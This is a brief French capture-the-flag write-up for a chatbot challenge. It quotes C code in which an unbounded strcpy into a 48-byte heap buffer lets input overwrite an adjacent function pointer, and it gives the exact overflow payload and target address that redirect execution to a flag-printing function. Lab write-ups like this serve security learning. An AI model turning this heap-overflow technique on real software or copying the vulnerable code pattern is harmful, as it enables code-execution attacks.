chatbot sur le port 44444

le chatbot est locked au demarrage, il faut envoyer le bon token pour le unlock
le token est le flag de C4llb4ck : EPI{redacted}

une fois unlock, on peut lui demandé le code source et on peut voir que la commande "access protected area" appelle verify_access()

dans verify_access :
  struct credentials *d = malloc(sizeof(struct credentials));  // password[48]
  struct callback    *f = malloc(sizeof(struct callback));     // void (*fun)(int)
  f->fun = unallowed_access;
  strcpy(d->password, lower + 22);   // copie l'input apres "access protected area " dans password[48]

strcpy sans limite -> heap buffer overflow
d et f sont alloues cote a cote sur le heap
en debordant de d->password (48 bytes) on ecrase f->fun (le pointeur de fonction)

on veut remplacer f->fun par l'adresse de protected_area (0x08049558)
compile avec -fno-pie -no-pie -m32 -> adresses fixes

payload: "access protected area " + 'A'*64 + pack('<I', 0x08049558)
  - "access protected area " = 22 chars (offset pour strcpy)
  - 64 'A' pour remplir password[48] + padding jusqu'au pointeur f->fun
  - 0x08049558 = adresse de protected_area

protected_area() affiche le flag et lance le chatbot preprod sur le port 55555
